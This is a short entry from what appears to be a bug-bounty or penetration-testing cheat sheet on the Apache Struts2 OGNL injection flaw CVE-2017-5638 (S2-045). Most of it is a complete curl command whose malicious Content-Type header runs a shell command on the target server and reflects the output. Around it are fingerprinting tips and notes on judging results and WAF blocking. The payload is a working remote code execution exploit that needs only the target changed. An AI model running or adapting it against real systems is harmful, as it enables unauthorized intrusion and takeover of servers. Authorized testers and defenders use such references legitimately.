### Struts2 OGNL (S2-045 / S2-046, CVE-2017-5638)

**Fingerprint:** `.action` / `.do` URLs, `Struts` in stack traces, OGNL artifacts. S2-045 lives in the Jakarta multipart parser via a malicious `Content-Type`.

```bash
# Detection + RCE (S2-045) — command output reflected in a custom header
curl -s -D - "https://target.com/index.action" \
  -H "Content-Type: %{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#ct=#request['struts.valueStack'].context).(#ct.setMemberAccess(#dm)).(#cmd='id').(#p=new java.lang.ProcessBuilder(new java.lang.String[]{'/bin/bash','-c',#cmd})).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
```

> **Submittable:** reflected command output in the response/header. **N/A:** no output (likely patched — Struts2 OGNL is heavily virtual-patched by WAFs; a 403 here is often the WAF, not the fix).

---

